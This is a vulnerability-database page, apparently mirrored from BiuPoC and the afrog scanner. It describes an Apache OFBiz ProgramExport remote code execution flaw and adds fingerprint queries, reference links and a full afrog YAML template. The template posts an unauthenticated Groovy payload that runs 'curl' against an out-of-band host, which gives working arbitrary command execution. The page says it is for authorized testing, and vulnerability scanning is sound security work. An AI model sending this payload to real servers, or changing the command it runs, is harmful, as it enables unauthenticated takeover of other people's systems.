---
title: 'apache-ofbiz-programexport-rce: Apache ofbiz programexport RCE'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Ofbiz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-ofbiz-programexport-rce.yaml
biupoc_url: https://poc.biu.life/ti/xoJWQ5DChna0HBm4Jp2Gt-ZUlKxS1GU8Sfj7QGL6dv3YUVAPyZVopcpH2FpZ0CRY1JPDbotUEfpEBPKJ1tfHJqKS1UE
references:
- https://www.rapid7.com/blog/post/2024/09/05/cve-2024-45195-apache-ofbiz-unauthenticated-remote-code-execution-fixed/
- https://github.com/Mr-xn/CVE-2024-32113
- https://www.zscaler.com/blogs/security-research/cve-2024-38856-pre-auth-rce-vulnerability-apache-ofbiz
- https://www.rapid7.com/db/modules/exploit/multi/http/apache_ofbiz_forgot_password_directory_traversal/
- https://blog.certcube.com/cve-2024-38856-rce-vulnerability-in-apache-ofbiz/
- https://blog.securelayer7.net/cve-2024-38856-apache-ofbiz-rce/
- https://www.cyfirma.com/research/cve-2024-38856-pre-authentication-remote-code-execution-rce-vulnerability-analysis-and-exploitation/
- https://www.darkreading.com/threat-intelligence/cisa-highlights-apache-ofbiz-flaw-after-poc-open-access
- https://www.secpod.com/blog/critical-apache-ofbiz-flaw-makes-waves-worldwide/
- https://blog.sonicwall.com/en-us/2024/08/sonicwall-discovers-second-critical-apache-ofbiz-zero-day-vulnerability/
- https://issues.apache.org/jira/browse/OFBIZ-13128
- https://nvd.nist.gov/vuln/detail/CVE-2024-38856
- https://nvd.nist.gov/vuln/detail/CVE-2024-45195
---

# apache-ofbiz-programexport-rce: Apache ofbiz programexport RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xoJWQ5DChna0HBm4Jp2Gt-ZUlKxS1GU8Sfj7QGL6dv3YUVAPyZVopcpH2FpZ0CRY1JPDbotUEfpEBPKJ1tfHJqKS1UE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Ofbiz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The programexport script in Apache ofbiz allows remote attackers to execute arbitrary code via a crafted request.fofa: app="Apache_OFBiz"zoomEye: app:"Apache OFBiz"

## PoC

```yaml
id: apache-ofbiz-programexport-rce

info:
  name: Apache ofbiz programexport RCE
  author: chaitin
  severity: critical
  verified: true
  description: |-
    The programexport script in Apache ofbiz allows remote attackers to execute arbitrary code via a crafted request.
    fofa: app="Apache_OFBiz"
    zoomEye: app:"Apache OFBiz"
  reference:
    - https://mp.weixin.qq.com/s/GfGb048u9VedzM2FhBJz8Q
    - https://stack.chaitin.com/vuldb/detail/2dbae0cb-0292-45ee-a66d-a2567b11b257
  tags: apache,ofbiz,rce
  created: 2023/12/29

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /webtools/control/ProgramExport?USERNAME=&PASSWORD=&requirePasswordChange=Y
      body: |
        groovyProgram=import+groovy.lang.GroovyShell%0D%0A%0D%0AGroovyShell+shell+%3D+new+GroovyShell%28%29%3B%0D%0Ashell.evaluate%28%27%22curl%20{{oobHTTP}}%22.execute%28%29%27%29
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_apache-ofbiz-programexport-rce-apache-ofbiz-programexport-rce.yaml`](../../pocs/2025/2025_apache-ofbiz-programexport-rce-apache-ofbiz-programexport-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-ofbiz-programexport-rce.yaml
- https://www.rapid7.com/blog/post/2024/09/05/cve-2024-45195-apache-ofbiz-unauthenticated-remote-code-execution-fixed/
- https://github.com/Mr-xn/CVE-2024-32113
- https://www.zscaler.com/blogs/security-research/cve-2024-38856-pre-auth-rce-vulnerability-apache-ofbiz
- https://www.rapid7.com/db/modules/exploit/multi/http/apache_ofbiz_forgot_password_directory_traversal/
- https://blog.certcube.com/cve-2024-38856-rce-vulnerability-in-apache-ofbiz/
- https://blog.securelayer7.net/cve-2024-38856-apache-ofbiz-rce/
- https://www.cyfirma.com/research/cve-2024-38856-pre-authentication-remote-code-execution-rce-vulnerability-analysis-and-exploitation/
- https://www.darkreading.com/threat-intelligence/cisa-highlights-apache-ofbiz-flaw-after-poc-open-access
- https://www.secpod.com/blog/critical-apache-ofbiz-flaw-makes-waves-worldwide/
- https://blog.sonicwall.com/en-us/2024/08/sonicwall-discovers-second-critical-apache-ofbiz-zero-day-vulnerability/
- https://issues.apache.org/jira/browse/OFBIZ-13128
- https://nvd.nist.gov/vuln/detail/CVE-2024-38856
- https://nvd.nist.gov/vuln/detail/CVE-2024-45195
